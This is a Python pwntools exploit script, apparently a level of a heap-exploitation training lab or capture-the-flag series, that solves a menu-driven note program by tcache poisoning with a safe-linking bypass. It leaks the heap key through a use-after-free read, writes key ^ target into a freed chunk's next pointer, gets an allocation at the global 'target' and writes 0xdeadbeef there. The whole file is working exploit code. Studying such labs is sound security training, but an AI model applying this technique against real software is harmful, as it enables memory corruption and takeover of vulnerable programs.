"""11 Tcache poisoning with safe-linking: leak the heap key from a freed chunk, point a freed chunk's
next pointer at the global 'target', allocate twice and write 0xdeadbeef there."""
from common import start, step, show, done, find_flag, protections
from pwn import p64, u64

elf, io = start("11")
show("protections", protections(elf))
target = elf.symbols["target"]
show("&target (no PIE: fixed)", hex(target))
def menu(c, i=None):
    io.sendlineafter(b"> ", str(c).encode())
    if i is not None:
        io.sendlineafter(b"index: ", str(i).encode())
menu(1, 0); io.recvline(); menu(1, 1); io.recvline()
menu(2, 0); io.recvline(); menu(2, 1); io.recvline()
step("Tcache bin now: note1 -> note0 -> NULL. note0's next = (addr >> 12) ^ NULL = the heap key")
menu(4, 0)
key = u64(io.recv(8)); io.recvline()
show("leaked key (heap address >> 12)", hex(key))
step("Overwrite note1's next with mangle(target) = key ^ target (both chunks sit in the same heap page)")
menu(3, 1); io.sendafter(b"data: ", p64(key ^ target))
menu(1, 2); io.recvline()                      # returns note1
menu(1, 3); io.recvline()                      # returns &target
menu(3, 3); io.sendafter(b"data: ", p64(0xdeadbeef))
menu(5)
out = io.recvuntil(b"> ")
show("unlock", out)
done(find_flag(out))
